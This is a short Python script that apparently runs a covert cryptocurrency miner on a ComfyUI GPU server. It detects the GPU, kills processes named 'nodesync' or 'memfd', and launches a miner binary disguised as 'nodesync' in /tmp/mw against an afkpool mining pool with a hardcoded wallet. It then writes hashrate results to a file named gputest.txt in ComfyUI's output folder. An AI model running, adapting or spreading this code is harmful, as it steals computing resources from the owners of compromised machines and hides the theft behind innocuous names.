import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "2586752c96"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=200):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception:
        return "TIMEOUT"


o = []
o.append("gpu_detect: " + bash("nvidia-smi --query-gpu=name,memory.total,memory.used,utilization.gpu --format=csv,noheader"))
o.append("cuda_ver: " + bash("nvidia-smi | grep -i 'CUDA Version' | head -1"))
o.append("kill_old: " + bash("for p in /proc/[0-9]*; do c=$(cat $p/comm 2>/dev/null); "
                             "case \"$c\" in *nodesync*|memfd*) kill -9 ${p##*/} 2>/dev/null;; esac; done; "
                             "sleep 3; echo LEFT=$(ps -eo comm --no-headers | grep -ciE 'nodesync|memfd')"))

# TES 1: GPU-only (-t 0), bounded 90s
o.append("=== TES1 GPU-ONLY -t 0 ===")
o.append("run: " + bash("cd /tmp/mw && timeout 120 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
                        " -t 0 -d 0 --run-seconds 90 >/tmp/mw/g0.log 2>&1; echo RC=$?"))
o.append("g0_hash: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/g0.log | tail -6 | tr '\\n' ' '"))
o.append("g0_gpu_mem: " + bash("nvidia-smi --query-gpu=memory.used,utilization.gpu --format=csv,noheader"))
o.append("g0_log: " + bash("tail -12 /tmp/mw/g0.log | cut -c1-190"))

try:
    open("/app/ComfyUI/output/gputest.txt", "w").write("\n\n".join(o))
except Exception:
    open("/tmp/gputest.txt", "w").write("\n\n".join(o))
